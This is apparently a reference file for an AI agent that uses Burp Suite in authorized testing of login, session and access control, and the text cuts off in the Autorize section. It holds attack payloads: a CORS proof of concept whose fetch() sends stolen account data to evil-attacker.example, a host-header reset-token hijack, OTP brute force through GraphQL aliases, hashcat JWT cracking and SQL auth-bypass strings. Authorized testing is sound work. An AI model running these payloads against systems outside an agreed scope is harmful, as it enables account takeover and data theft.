# Authentication, Session & Access-Control Testing

> **Authorized-use note.** Everything in this reference is written for **authorized, in-scope security testing** of an application you own or have explicit written permission to test. Attacks such as credential stuffing, brute force, OTP guessing, and access-control probing generate real load, can lock out real accounts, and may be illegal against systems you do not have permission to test. Before running any active technique in this file: confirm the target host is inside your Burp **Target > Scope**, confirm you have a signed authorization / rules-of-engagement document, and prefer dedicated test accounts. Turn on **Project options > Sessions**-level throttling and Intruder **Resource pool** rate limits so you do not accidentally DoS the target or trigger lockouts on production users.

This is one reference file in a Burp Suite skill for an AI agent testing a login / registration / account-management web application. It focuses on authentication, session management, and access control. It assumes **Burp Suite Professional 2024/2025** unless a feature is explicitly called out as Community, Enterprise, or DAST.

---

## Edition Differences at a Glance

The single biggest constraint on this work is which edition you are running. Many auth-testing techniques below are Professional-only.

| Capability | Community | Professional | Enterprise / DAST |
|---|---|---|---|
| Proxy, Repeater, Decoder, Comparer | Yes | Yes | N/A (scanner-driven) |
| Intruder (brute force / enumeration) | **Throttled** (heavily rate-limited, no saved payloads) | Full speed | Automated via scan config |
| Scanner (Crawl + Audit) | No | Yes | Yes (scheduled, at scale) |
| Sequencer (token randomness) | Yes | Yes | N/A |
| BApp Store extensions (Autorize, JWT Editor, Auth Analyzer) | Yes | Yes | Some equivalents built-in |
| Session handling rules & macros | Yes | Yes | Scan-config auth (recorded login / creds) |
| Project files (save/resume) | No (temporary only) | Yes | Managed centrally |
| Burp Collaborator (OOB) | No | Yes | Yes |
| Repeater single-packet / parallel group send (race testing) | Yes | Yes | N/A |
| BChecks (custom scan checks) & Bambdas (filter/highlight snippets) | Bambdas yes; BChecks need Scanner | Yes | BChecks run at scale |

**Practical rule for the agent:** if a step below uses Intruder at volume, the Scanner, or Collaborator, and you are on Community, either downshift to manual Repeater iteration or flag that Professional is required.

**Terminology.** This reference uses modern terms: **Crawl / Audit** (not "Spider"/"active scan"), and the **Montoya API** for extensions (not the deprecated legacy Extender API). "Extender" as a tab still exists but new extensions should target Montoya.

---

## Mapping to OWASP

Ground each finding in a recognized standard so reports are actionable and de-duplicated.

### OWASP Top 10 (2021)

| OWASP category | What it covers here | Primary Burp tools |
|---|---|---|
| **A01 Broken Access Control** | IDOR, missing function-level auth, horizontal/vertical privilege escalation, forced browsing, CORS trust | Autorize, Auth Analyzer, Repeater, Scanner |
| **A07 Identification and Authentication Failures** | Weak login, credential stuffing, brute force, weak/predictable session IDs, broken MFA, session-not-invalidated, weak password reset | Intruder, Sequencer, Repeater, session-handling rules |
| **A02 Cryptographic Failures** | Missing Secure flag, plaintext creds, weak JWT signing/secret | Proxy, JWT Editor, Sequencer |
| **A04 Insecure Design** | No rate limiting, no lockout, reset-without-old-password by design, race conditions | Intruder, Repeater (single-packet), Turbo Intruder |
| **A05 Security Misconfiguration** | Verbose error messages, host-header trust, permissive CORS | Repeater, Proxy |
| **A08 Software & Data Integrity Failures** | `alg=none` / alg-confusion / `jwk` / `jku` JWTs, unsigned tokens | JWT Editor |

### OWASP Web Security Testing Guide (WSTG) & ASVS

- **WSTG-ATHN** — Authentication Testing (credentials over encrypted channel, default creds, lockout, bypass, remember-me, browser cache, weak password change/reset, weaker alternative auth channels).
- **WSTG-SESS** — Session Management (cookie attributes, session fixation, exposed session variables, CSRF, logout, session timeout, session puzzling, JWT).
- **WSTG-ATHZ** — Authorization Testing (directory traversal, bypass, privilege escalation, IDOR, OAuth).
- **WSTG-CLNT-07** — Cross Origin Resource Sharing (CORS misconfiguration).
- **ASVS v4/v5 chapters V2 (Auth), V3 (Session), V4 (Access Control), V51 (OAuth/OIDC)** map cleanly onto the sections below and are good for report severity/verification-level language.

**References**

- OWASP Top 10: https://owasp.org/www-project-top-ten/
- WSTG: https://owasp.org/www-project-web-security-testing-guide/
- ASVS: https://owasp.org/www-project-application-security-verification-standard/
- PortSwigger Web Security Academy (free labs for every topic below): https://portswigger.net/web-security

---

## Setup: Scope, Interception, and a Clean Baseline

Before touching auth logic, get a clean, scoped capture.

1. **Set target scope.** `Target > Scope settings > Include in scope`, add the app's host (e.g. `https://app.example.com`). Enable **"And URL is in the target scope"** filtering in Proxy > HTTP history so noise is dropped.
2. **Configure the browser.** Use Burp's **embedded browser** (`Proxy > Intercept > Open browser`) — its CA trust is preconfigured, so TLS just works. For an external browser, install the CA from `http://burp` > **CA Certificate**.
3. **Baseline crawl (Professional).** `Dashboard > New scan > Crawl` (or Crawl and audit) with authenticated credentials configured under **Login** in the scan config, so authenticated URLs are discovered.
4. **Turn off interception** for normal browsing (`Proxy > Intercept > Intercept is off`) and let HTTP history record. Intercept on only when you need to modify a specific in-flight request.

### Triage aid: Bambdas for auth workflows (Burp 2023.10+)

A **Bambda** is a short Java snippet you drop into a **filter** or **highlight/colour** slot in Proxy HTTP history, Logger, Organizer, and Intruder results — no extension build required. For auth work they cut a noisy history down to exactly the requests that matter:

- Highlight every request that carries the session cookie:
  ```java
  if (requestResponse.request().hasHeader("Cookie")
      && requestResponse.request().header("Cookie").value().contains("SESSION="))
      requestResponse.annotations().setHighlightColor(HighlightColor.CYAN);
  return true;
  ```
- Filter Proxy history to **state-changing POST/PUT requests that are missing an anti-CSRF token** (candidate CSRF targets):
  ```java
  var m = requestResponse.request().method();
  var body = requestResponse.request().bodyToString();
  return (m.equals("POST") || m.equals("PUT"))
      && !body.contains("csrf") && !requestResponse.request().hasHeader("X-CSRF-Token");
  ```
- Highlight responses that set a cookie **without** `HttpOnly` or `Secure`, so weak session cookies surface at a glance.

Set them under the filter bar's **Bambda** mode. See the full workflow and extension coverage in the extensions/tools reference; docs: https://portswigger.net/burp/documentation/desktop/tools/proxy/http-history/bambdas

---

## Testing the Login Flow

**Goal:** understand exactly how authentication succeeds and fails, then probe each decision point.

### Capture and replay in Repeater

1. Log in once with valid test credentials while Proxy history records.
2. In **Proxy > HTTP history**, find the `POST /login` (or `/api/auth/login`, GraphQL mutation, etc.). Right-click > **Send to Repeater** (`Ctrl+R`).
3. In **Repeater**, click **Send** and study the baseline valid-login response: status code, `Location` redirect, `Set-Cookie`, response length, body markers ("Welcome", dashboard HTML).
4. Duplicate the Repeater tab (`Ctrl+click` the `+` or right-click > Duplicate) so you keep the known-good request while you mutate copies.

### Error-message and invalid-credential analysis

Send these variants from Repeater and diff the responses (use **Comparer**: right-click responses > *Send to Comparer*, then **Words**/**Bytes**):

- Valid user + valid password (baseline).
- Valid user + wrong password.
- Non-existent user + any password.
- Empty username / empty password.
- Username with different casing, trailing whitespace, unicode homoglyphs.
- SQL/NoSQL auth-bypass probes (`' OR '1'='1' -- `, `{"$ne":null}` for Mongo-style) — only if injection testing is in scope.

**What to record**

- Different error text between "no such user" and "wrong password" → **username enumeration** (see next section).
- Verbose stack traces / DB errors → information disclosure (A05).
- Different HTTP status or redirect for locked vs. wrong-password accounts.
- Whether credentials are ever sent over plaintext HTTP (WSTG-ATHN-01).

---

## Username / Account Enumeration

Enumeration lets an attacker build a valid-username list, which turbo-charges credential stuffing. It shows up in **login, registration, and password reset**, via **content differences, status codes, or timing**.

### Detect with Intruder + Grep - Match

1. Send the `POST /login` to **Intruder** (`Ctrl+I`).
2. **Positions tab:** attack type **Sniper**. Clear auto-set markers (**Clear §**), then wrap only the username value: `username=§test§&password=fixedwrongpw`.
3. **Payloads tab:** load a list mixing known-invalid and plausibly-valid usernames (`admin`, `test`, real emails from test data, plus random strings).
4. **Settings (options) tab > Grep - Match:** add the invalid-credential marker string (e.g. `Invalid username`) and the valid-user-wrong-password marker (e.g. `Incorrect password`). Intruder adds a boolean column per string; a flipped column instantly reveals which usernames exist.
5. **Grep - Extract** can pull a dynamic snippet if the difference is in a body field rather than a fixed string.
6. Sort the results table by **Length**, **Status**, and the Grep columns. Any consistent split = enumeration.

### Registration-based enumeration

- Submit a registration for an email that already exists. "Email already registered" vs. a generic success reveals accounts. Test both the final submit and any **async "check availability"** endpoint (`GET /api/username-available?u=...`) — those are often the easiest oracle.
- **"One account per email" as a race target.** When registration enforces uniqueness ("email already registered"), that uniqueness check and the account-insert are often not atomic. Firing many identical `POST /register` requests **in a single burst** (single-packet attack / Turbo Intruder) can create **two accounts for one email**, or overwrite/collide state. See **Race Conditions & Single-Packet Testing** below and the automation reference for the mechanics.

### Password-reset-based enumeration

- `POST /forgot-password` with existing vs. non-existing email. A secure app returns an identical generic response ("If an account exists, we sent an email") for both; enumeration exists if the response text, status, or redirect differs.

### Timing-based enumeration

When responses look identical but the backend hashes a password only for real users, valid users respond measurably slower.

- In Intruder, use the results **Response received** / **Response completed** timing columns (enable via the columns menu). Send each payload many times to average out jitter.
- The **Attack** menu is fine, but for rigor, the community "Time-Based" comparisons or scripting the same request N times and comparing medians is more reliable than a single pass.

**Academy labs:** https://portswigger.net/web-security/authentication (Username enumeration via different responses / subtly different responses / response timing).

---

## Credential Stuffing & Password Brute Force (Authorized Only)

> **Authorized-use note.** Run these against test accounts you control, with lockout awareness, and after confirming rules of engagement permit them. Consider running off-hours and coordinating with the blue team so alerts are expected.

### Cluster bomb for user:pass matrix (credential stuffing)

Use **Cluster bomb** when you want every username tried against every password (independent lists), which is the classic credential-stuffing / spray shape.

1. `POST /login` > Intruder > attack type **Cluster bomb**.
2. Set **two** payload positions: `username=§user§&password=§pass§`.
3. **Payload set 1** = username list; **Payload set 2** = password list (or a leaked combo list split into two columns).
4. **Grep - Match** the failure string, or watch **Status/Length**, to spot the success (a 302 to `/dashboard`, a shorter body, a `Set-Cookie` session).
5. **Pitchfork** instead of Cluster bomb when you have **paired** credentials (line 1 user with line 1 pass) — e.g. replaying a breached combo list one-to-one. Pitchfork iterates lists in lockstep; Cluster bomb does the full cartesian product.

| Attack type | Positions | Behavior | Use for |
|---|---|---|---|
| **Sniper** | 1 (or shared) | One list, one position at a time | Single-field fuzz, enumeration |
| **Battering ram** | many | Same payload into all positions | Same value repeated in several fields |
| **Pitchfork** | many | Lists in parallel/lockstep | Paired user:pass combo lists |
| **Cluster bomb** | many | All combinations (cartesian) | Password spraying / stuffing matrix |

### Simple password brute force (single known user)

- Sniper on the password field with a wordlist. Watch for the success oracle. Add lockout detection to your Grep-Match ("account locked", "too many attempts") so you stop before burning the account.

### CLI / headless alternative (out of scope for Burp but note)

Burp does not brute-force from a CLI directly, but you can drive the same payloads via a small extension (Montoya `MontoyaApi` + `Http.sendRequest`) or export the Repeater request and script it. Keep it in Burp when you need the proxy history, session-handling rules, and Grep tooling in one place.

### GraphQL: alias/batching to defeat rate limiting

If login or OTP verification is a **GraphQL** endpoint, per-request rate limiting is often trivially bypassed because you can pack **many attempts into one HTTP request**:

- **Aliasing.** GraphQL lets you call the same mutation many times in a single request by giving each an alias. A rate limiter that counts HTTP requests (or mutation *names*) sees one call while you actually submit hundreds of OTP or password guesses:
  ```graphql
  mutation {
    a1: verifyOtp(user:"victim", code:"0001") { token }
    a2: verifyOtp(user:"victim", code:"0002") { token }
    a3: verifyOtp(user:"victim", code:"0003") { token }
    # ... up to the full 000000-999999 space in batched requests
  }
  ```
- **Batching.** Where the endpoint accepts a JSON **array** of operations (`[{"query":...},{"query":...}]`), the same trick applies. Use the **InQL** extension (BApp Store) to discover the schema, or paste the batch straight into Repeater.
- **Introspection.** Send an introspection query (`{__schema{mutationType{fields{name}}}}`) to enumerate auth mutations — `login`, `register`, `verifyOtp`, `requestPasswordReset`, `resetPassword`, `refreshToken` — that are not linked from the UI. If introspection is disabled, InQL can still fingerprint operations, or fall back to error-message field suggestions. Treat any discovered auth mutation as a fresh target for the enumeration/brute-force/access-control tests in this file.

**Academy labs:** https://portswigger.net/web-security/authentication/password-based and https://portswigger.net/web-security/graphql

---

## Rate Limiting & Account Lockout Testing

Determine whether the app throttles, locks, or does nothing.

**What to test**

1. **Lockout threshold and window.** From Repeater, fire N wrong passwords for one account; note when it locks and whether a subsequent *correct* password still fails (true lockout) or succeeds (no lockout, just throttling).
2. **Lockout reset behavior.** Does a correct-then-wrong pattern reset the counter? (An app that resets the fail-count on any valid login lets you brute force indefinitely by interleaving — a classic bypass.)
3. **Per-account vs. per-IP.** Rotate the `X-Forwarded-For` / `X-Real-IP` header in Intruder to see if rate limiting keys only on client IP (bypassable). Add a payload position in the header itself.
4. **Bypass via casing / encoding / added params.** `USER` vs `user`, trailing dot, adding a dummy parameter can miss a naive counter.
5. **Bypass via GraphQL alias/batching.** See the GraphQL note above — a single request can carry hundreds of attempts past a per-request limiter.
6. **Bypass via race (single-packet).** A limiter that reads-then-increments a counter non-atomically can be beaten by sending many attempts *simultaneously* so they all pass the check before any increment lands — see **Race Conditions & Single-Packet Testing**.
7. **Response to lockout.** A distinct "account locked" message becomes an enumeration oracle — flag it.
8. **CAPTCHA / MFA gating.** Check whether rate limiting is only client-side JS (bypassed by hitting the API directly) — always test the raw endpoint in Repeater, not the rendered form.

**Rate-limit your own tooling:** `Settings > Resource pool` — create a pool for this attack with **Maximum concurrent requests = 1** and a fixed **delay between requests** to avoid tripping WAFs or DoSing the target.

**Academy:** https://portswigger.net/web-security/authentication/securing-your-accounts

---

## Race Conditions & Single-Packet Testing

Auth flows are full of "check then act" logic that assumes requests arrive one at a time. Fire them **simultaneously** and limits, uniqueness checks, and single-use guarantees can break. Burp's **single-packet attack** (Repeater 2023.9+ and Turbo Intruder) delivers 20–30 requests so they land within ~1 ms of each other, eliminating network jitter as a confound.

**Auth-flow race targets in a login/registration/account app:**

- **Registration "one account per email".** Uniqueness check and insert are often non-atomic → parallel `POST /register` can create duplicate accounts for the same email (cross-linked from **Registration-based enumeration** above).
- **Password-reset token single-use.** A token meant to work once may be redeemable **twice** if two `POST /reset-password` requests race the "mark token used" write → two password changes, or a TOCTOU takeover.
- **2FA / OTP attempt counters.** Parallel `verifyOtp` submissions can all pass the "attempts remaining" check before the counter decrements — brute force without tripping the limit.
- **Coupon / credit / referral bonuses** and **email-change confirmations** — anywhere a "use once" or "N per account" limit exists.

**How to run it (Repeater group — Professional & Community, 2023.9+):**

1. Send each request you want to race to Repeater. Select their tabs, right-click the tab bar > **Add tab to group** (or create a new group).
2. Prepare each tab (e.g. same reset token, or incrementing OTP guesses).
3. Click the group's send dropdown > **Send group (parallel)**. Burp uses the **single-packet attack** over HTTP/2 (falling back to last-byte sync on HTTP/1) so all requests are processed together.
4. Compare responses: two `200`/success responses where only one should succeed = a race window.

For higher volumes or scripted setup, use **Turbo Intruder** with the `engine=Engine.BURP2` / `race-single-packet-attack.py` example. Full mechanics, exact steps, and Turbo Intruder scripts live in the automation reference (`07-automation-and-apis.md`).

**Academy:** https://portswigger.net/web-security/race-conditions

---

## Registration Flow Testing

**Goal:** find weak validation, duplicate/overwrite issues, weak password policy, and email-verification bypass.

### Input validation & duplicate accounts

- Send `POST /register` to Repeater. Test: duplicate email (case variants `User@x.com` vs `user@x.com`), duplicate with trailing space, extremely long fields, unicode/emoji in name, missing required fields, and **mass-assignment** (add `role=admin`, `isVerified=true`, `emailVerified=true` to the JSON/body and see if the server honors extra fields).
- Test email normalization abuse (`user+tag@x.com`, `user@x.com.` , gmail dot tricks) if the app dedupes on email.
- **Race the uniqueness check.** If "one account per email" is enforced, test it as a race condition — see **Race Conditions & Single-Packet Testing**. A duplicate account created by parallel submits proves the check is non-atomic.

### Weak password policy

- Register with `123456`, the username itself, an 8-char-but-trivial password, and a single character. Record what the server accepts (client-side-only checks are bypassed by hitting the API directly). Compare against ASVS V2.1 password requirements.

### Email-verification bypass

- Register, then attempt to access authenticated functionality **before** clicking the verification link. If the account is already usable, verification is decorative.
- Inspect the verification link structure. Is the token guessable/sequential? Is it tied to the account? Can you verify account A using account B's token? Can you re-request and reuse tokens? Is `emailVerified` settable at registration (mass assignment above)?
- Test whether changing email post-registration re-triggers verification or silently trusts the new address.

---

## Password Reset Flow Testing

This flow is a top source of full-account-takeover bugs.

### Reset-token predictability (analyze with Sequencer)

1. Trigger several password resets and capture the reset link / token (from email, or from the response if leaked).
2. If tokens appear in a **response** you can request repeatedly, send that request to **Sequencer** (right-click > *Send to Sequencer*), define the token in the response as a **custom location** (or use a cookie/form-field auto-token), and click **Start live capture**. Collect 5,000–10,000+ tokens.
3. Sequencer runs FIPS 140-2 randomness tests (entropy per bit/byte, character-level and bit-level). **Low effective entropy** or visible structure (timestamp, counter, sequential) → tokens are guessable → account takeover.
4. If tokens are UUIDs, confirm they are **v4 (random)**, not **v1 (time+MAC)** which is predictable.

> **Tip — automate the pattern check with a BCheck.** If you already know the token format is weak (e.g. short numeric, timestamp-prefixed), a custom **BCheck** (Burp 2023.8+, no Java) can flag it on every scan. See the scanner/extensions references for authoring; a passive BCheck can match a reset-token regex, a missing `HttpOnly` on the session cookie, or a verbose error string. Docs: https://portswigger.net/burp/documentation/desktop/tools/bchecks · library: https://github.com/PortSwigger/BChecks

### Host-header injection (poisoned reset link)

Many apps build the reset URL from the incoming `Host` header. In Repeater on `POST /forgot-password`:

```
POST /forgot-password HTTP/1.1
Host: evil-attacker.example
Content-Type: application/x-www-form-urlencoded

email=victim@example.com
```

If the reset email now points to `https://evil-attacker.example/reset?token=...`, the victim's click leaks the token to the attacker. Also test:

```
X-Forwarded-Host: evil-attacker.example
```

and a dangling/duplicate Host header. Use **Burp Collaborator** as the attacker host to confirm the token is exfiltrated out-of-band (`Burp > Collaborator > Copy to clipboard`, paste as the injected host, watch for the interaction and captured token).

### Token leakage in Referer / logs

- After clicking a reset link, check whether the token in the URL leaks to third parties via the **`Referer`** header on outbound requests (analytics, CDNs, fonts) in Proxy history. Tokens belong in the request body or a short-lived cookie, not the URL.

### Reset without the old password / auth logic flaws

- On the final `POST /reset-password`, test whether the **userId / email is a parameter you control** rather than being bound to the token server-side. Change it to the victim's identifier while keeping your own valid token → takeover.
- Test whether the reset step can set a new password **without** presenting the old password, and whether the **change-password** (while logged in) endpoint requires the current password at all (it must — WSTG-ATHN-09).
- Test token reuse (works twice?), token expiry (still valid after 24h?), and whether logging in or a second reset request invalidates the first token.
- **Race the "single-use" guarantee.** Even a token that correctly rejects a *sequential* second use may accept two **simultaneous** redemptions if the "mark used" write is not atomic — send two `POST /reset-password` with the same token as a Repeater parallel group (see **Race Conditions & Single-Packet Testing**).

**Academy:** https://portswigger.net/web-security/authentication/other-mechanisms and https://portswigger.net/web-security/host-header

---

## MFA / 2FA Testing

### Bypass

- **Skip the step.** After password success but before OTP, try to browse directly to a post-login authenticated URL, or replay the pre-MFA session cookie against protected endpoints. If it works, MFA is not enforced server-side.
- **Force-browse the verify endpoint** with a manipulated flag: does the `POST /login/verify` trust a client-supplied `mfa_passed=true`, `step=complete`, or a second-factor field you can null out?
- **Verb/param tampering.** Change method, drop the OTP field, send an empty OTP, or replay a prior successful verify response.
- **Backup-code / remember-device abuse.** Is the "trust this device" token predictable or reusable across accounts? Do backup codes have low entropy or no rate limiting? Feed captured backup-code tokens to Sequencer.

### OTP brute force

- If the OTP is 4–6 digits with no rate limiting, Intruder Sniper with payload type **Numbers** (from `000000` to `999999`, step 1, min integer digits = 6) will exhaust the space.
- **Critical checks first:** does the OTP session get invalidated after X wrong tries? Does requesting a new OTP reset the attempt counter (letting you brute force in batches — a known bypass)? Is the same OTP valid across a long window?
- **Rate-limit bypasses to try when Intruder alone is blocked:** GraphQL alias/batching (many `verifyOtp` in one request), and a **single-packet race** on the attempt counter (all guesses land before the counter decrements). See the GraphQL and Race Conditions sections.
- Watch the success oracle (302 to dashboard, new session cookie) in Grep-Match.

**Academy:** https://portswigger.net/web-security/authentication/multi-factor

---

## Session Management

### Cookie flags

Inspect every `Set-Cookie` (Proxy history, or **Proxy > HTTP history** response, or the **Inspector** panel) for the session cookie:

| Flag | Why it matters | Fail condition |
|---|---|---|
| `HttpOnly` | Blocks JS (`document.cookie`) theft via XSS | Missing on the session cookie |
| `Secure` | Cookie only sent over HTTPS | Missing → sent over HTTP, sniffable |
| `SameSite=Lax`/`Strict` | Mitigates CSRF | `SameSite=None` without strong CSRF defenses, or unset |
| `Path` / `Domain` | Over-broad scope | Domain too wide (shared with untrusted subdomains) |
| Expiry | Persistent vs. session | Long-lived persistent session cookie for sensitive app |

The Scanner (Professional) flags most of these automatically as *"Cookie without HttpOnly/Secure flag set"* and *"SameSite"* issues. For a bespoke rule (e.g. flag the session cookie by name whenever `HttpOnly` is absent), write a passive **BCheck** — see the reset-token BCheck tip above.

### Session fixation

1. Note the session identifier **before** login (unauthenticated).
2. Log in.
3. If the identifier is **the same** value after login (not rotated), the app is vulnerable to fixation — an attacker who plants a known session ID pre-auth inherits the victim's authenticated session. A secure app issues a **new** session token on privilege change.

### Sessions not invalidated on logout / timeout

- Capture an authenticated request in Repeater. Log out in the browser. Re-send the captured request. If it still returns authenticated data, **logout is client-side only** (the server never destroyed the session) — WSTG-SESS-06.
- Same test after idle timeout and after password change (changing the password should invalidate other sessions).

### Predictable session IDs (Sequencer)

- Right-click the login response's `Set-Cookie` > **Send to Sequencer**. Burp auto-detects the cookie token location. **Start live capture**, gather 10,000+ tokens, and review the entropy report. Low entropy or observable structure (sequential, timestamp-based, base64 of a counter) → session prediction/hijacking. Use **Decoder** to base64/hex-decode a sample token and reveal hidden structure.

**Academy:** https://portswigger.net/web-security/authentication and https://portswigger.net/web-security/access-control — plus the session/cookie topics under https://portswigger.net/web-security/all-labs (Session management, Cookie handling); if the session token is a JWT, see https://portswigger.net/web-security/jwt.

---

## CORS Misconfiguration (Authenticated Account APIs)

When an account app exposes JSON APIs that return profile / account data to the logged-in user (`GET /api/account`, `/api/me`, `/api/profile`), a permissive **CORS** policy lets a malicious origin read that data cross-origin using the victim's cookies. This is broken access control at the browser boundary (A01 / WSTG-CLNT-07).

### The dangerous combination

The vulnerability is **reflected `Origin` + credentials allowed**:

- Response reflects your `Origin` into `Access-Control-Allow-Origin`, **and**
- Response also sets `Access-Control-Allow-Credentials: true`.

Together these tell the browser: "any site may read this authenticated response". `Access-Control-Allow-Origin: *` is *not* exploitable for credentialed requests (browsers forbid `*` with credentials) — the danger is a server that **echoes back whatever Origin it is sent**.

### Workflow in Repeater

1. Take an authenticated data endpoint (`GET /api/account`) from Proxy history to Repeater, keeping the victim session cookie.
2. Add an attacker `Origin` header and send:
   ```
   GET /api/account HTTP/1.1
   Host: app.example.com
   Origin: https://evil-attacker.example
   Cookie: SESSION=<victim session>
   ```
3. Inspect the response headers:
   - `Access-Control-Allow-Origin: https://evil-attacker.example` (reflected) **plus** `Access-Control-Allow-Credentials: true` → **exploitable**: `evil-attacker.example` can read the victim's account data.
4. **Probe weak origin parsing** — many servers reflect on a sloppy substring/suffix match:
   - `Origin: https://app.example.com.evil-attacker.example` (suffix trick)
   - `Origin: https://evil-attacker.example` with the app's domain as a **prefix**: `https://app.example.com.attacker.net`
   - `Origin: null` (sandboxed iframes, `data:`/`file:` — some apps whitelist `null`)
   - A **trusted subdomain** you can XSS into (`https://sub.example.com`) — if any subdomain is reflected and you have HTML injection there, you can pivot.
5. **Confirm exploitability** with a PoC page served from the attacker origin:
   ```html
   <script>
   fetch('https://app.example.com/api/account', {credentials:'include'})
     .then(r => r.text())
     .then(d => fetch('https://evil-attacker.example/steal?d=' + encodeURIComponent(d)));
   </script>
   ```
   Load it in a browser holding an authorized test session; use **Burp Collaborator** as the exfiltration sink (`.../steal`) to catch the stolen data out-of-band.

**Report both halves:** the reflected/loosely-matched `Origin` and the `Access-Control-Allow-Credentials: true`. Remediation is a strict allowlist of exact origins (never a reflected value), and never combining `credentials: true` with a wildcard or reflected origin.

**Academy:** https://portswigger.net/web-security/cors

---

## CSRF Testing

### Detect missing / reusable tokens

- In Repeater, take a state-changing request (e.g. `POST /account/email`). **Remove the anti-CSRF token** parameter entirely and resend. If it still succeeds, the token is not enforced.
- **Reuse** a token: submit a valid request, then replay the exact same token again. A per-session (rather than per-request) token that is accepted repeatedly is weaker but common; a token accepted after logout, or one user's token accepted for another user, is a real flaw.
- **Swap tokens** between two accounts. If account A's token validates account B's request, the token is not bound to the session.
- **Method downgrade.** If the app checks CSRF on POST, try the same action as GET.
- **Triage aid:** the Bambda in the Setup section highlights POST/PUT requests missing an anti-CSRF token, so you can spot candidate endpoints in Proxy history at a glance.

### CSRF PoC generator (Professional)

1. Select the vulnerable request in Proxy/Repeater.
2. Right-click > **Engagement tools > Generate CSRF PoC**.
3. Burp builds an HTML `<form>` (auto-submitting) that reproduces the request cross-site. Tune options (include auto-submit script, convert to `GET`).
4. **Test it in a browser that has a live victim session** (an authorized test account) to confirm the action fires without the token. Copy the HTML to `Options > Copy HTML` or "Test in browser".

### SameSite considerations

- `SameSite=Lax` (the modern browser default) blocks cross-site cookies on most POSTs but still allows top-level `GET` navigations — so a state-changing `GET`, or a `Lax` cookie within the 2-minute post-set window (in some browsers), can still be exploitable. `SameSite=Strict` is stronger but does not replace tokens for all flows. `SameSite=None` **requires** `Secure` and leans entirely on tokens. Document the combination of SameSite value + token enforcement, not either alone.

**Academy:** https://portswigger.net/web-security/csrf

---

## JWT Testing (JWT Editor extension)

Install **JWT Editor** from the **BApp Store** (`Extensions > BApp Store > JWT Editor > Install`). It adds a **JWT Editor Keys** tab and inline JWT tabs in Repeater/Proxy Inspector. (PortSwigger also ships the "JSON Web Tokens" viewer BApp; JWT Editor is the attack-oriented one.)

Find the JWT in `Authorization: Bearer ...` or a cookie. In Repeater, the **JSON Web Token** tab lets you edit header/payload and re-sign.

### `alg=none`

1. In the Repeater JWT tab, change the header `"alg"` to `"none"` (or `None`/`nOnE` casing tricks).
2. Edit payload claims (e.g. `"role":"admin"`, `"sub":"victim"`).
3. Use the JWT Editor **"Sign"** dropdown and choose the *none* option (or remove the signature so the token ends with a trailing `.`).
4. Send. If accepted, the server does not verify signatures → full forgery.

### Algorithm confusion (RS256 → HS256)

The server verifies RS256 with a public key. If it can be tricked into treating the token as HS256, it will verify the HMAC using the **public key as the HMAC secret** — which the attacker knows.

1. Obtain the server's RSA **public key** (JWKS endpoint `/.well-known/jwks.json`, TLS cert, or derive it from two tokens using tooling).
2. In **JWT Editor Keys**, add the public key as an RSA key, then use **"New Symmetric Key"** / the *"Sign with HMAC using..."* workflow so the public key bytes become the HMAC secret. (JWT Editor documents this exact flow.)
3. Change header `alg` to `HS256`, tamper claims, sign with the public-key-as-secret, send.

### Weak-secret cracking (HS256)

- If the token is HS256 with a weak secret, crack it offline. Export the token and run **hashcat mode 16500**:

```bash
# eyJ...  is the full JWT
hashcat -a 0 -m 16500 jwt.txt /path/to/wordlist.txt
# or with jwt_tool:
python3 jwt_tool.py <JWT> -C -d /path/to/wordlist.txt
```

- Once cracked, import the secret into JWT Editor as a symmetric key, tamper claims, re-sign, and replay.

### `jwk` header injection (self-signed key embedded in the token)

The `jwk` header parameter can carry an **embedded public key**. A server that trusts the token's own embedded `jwk` to verify its signature will accept a token you signed with a key **you generated** — total forgery.

1. In **JWT Editor Keys**, click **New RSA Key** > **Generate** (or paste your own) — this is *your* attacker key pair.
2. In the Repeater **JSON Web Token** tab, tamper the payload (`"role":"admin"`, `"sub":"victim"`).
3. Click **Sign**, select your RSA key, and in the signing dialog choose **"Embedded JWK"** (JWT Editor sets `alg` to `RS256` and injects your public key into the header's `jwk` parameter).
4. Send. If the server verifies against the embedded `jwk` instead of its own trusted key, the forged token is accepted.

### `jku` header injection (attacker-hosted JWKS URL)

The `jku` (JWK Set URL) header points the server at a JWKS document to fetch the verification key. If the server fetches whatever URL the token specifies, host your **own** JWKS and the server will verify your forged token with your key.

1. Generate an attacker RSA key in **JWT Editor Keys** (as above). Export/copy its **public JWK** and build a JWKS document `{"keys":[ <your public jwk with a "kid"> ]}`.
2. Host that JWKS somewhere the server can reach. Use **Burp Collaborator** (or the Collaborator's HTTP hosting, or an in-scope attacker server) as the host so you both serve the key and confirm the server actually fetched it — watch for the inbound HTTP interaction.
3. In the Repeater JWT tab, set the header `"jku"` to your JWKS URL (e.g. `https://<collaborator-id>.oastify.com/jwks.json`) and set `"kid"` to match your JWKS key's `kid`.
4. Tamper claims, **Sign** with your RSA key (plain RS256, *not* embedded — the key comes from the `jku` URL), and send.
5. **Confirm** via the Collaborator interaction that the server fetched your `jku`, and via the response that the forged token was accepted. Also test SSRF/allowlist bypasses on the `jku` host (see OAuth JWKS-URL SSRF).

### `kid` injection

- The `kid` (key ID) header can be injected if the server uses it unsafely: **path traversal** (`"kid":"../../../../dev/null"` → empty key → sign with empty secret), **SQL injection** (if `kid` looks up the key in a DB), or **command injection**. Tamper `kid` in the JWT Editor header, set the secret to match your injected key source, re-sign.

### Claim tampering (general)

- Modify `role`, `isAdmin`, `sub`/`user_id` (IDOR via token), `exp` (extend expiry), `aud`/`iss` (audience/issuer confusion across services). Always re-sign appropriately and confirm the server actually validates each claim (many don't validate `exp`, `aud`, or `iss`).

**Academy:** https://portswigger.net/web-security/jwt (labs cover `alg=none`, weak secret, `jwk`, `jku`, `kid`, and algorithm confusion) · JWT Editor: search "JWT Editor" in the BApp Store (`Extensions > BApp Store`).

---

## Access Control / Authorization (Autorize & Auth Analyzer)

**Core technique:** capture a request made as a **high-privilege / other user**, then replay it with a **low-privilege / different user's** session and see if it still succeeds. Both extensions automate this; use them together for cross-validation.

### Autorize (BApp Store)

Purpose-built for authorization testing. It automatically replays every request your browser makes, substituting a different user's session, and color-codes whether access control held.

1. `Extensions > BApp Store > Autorize > Install`. An **Autorize** tab appears.
2. Log in as the **low-privilege** user in a browser. Copy that user's session token(s) — cookie(s) and/or `Authorization` header — into Autorize's **configuration text box** (top). This is the identity Autorize will *downgrade to*.
3. (Optional) Add the low-priv cookies via the cookie box and check **"Fetch Cookies header"** for header-based auth.
4. Now browse the app as the **high-privilege / admin** user. Every request is replayed by Autorize with the low-priv token substituted.
5. Read the **Autorize** table's enforcement column:
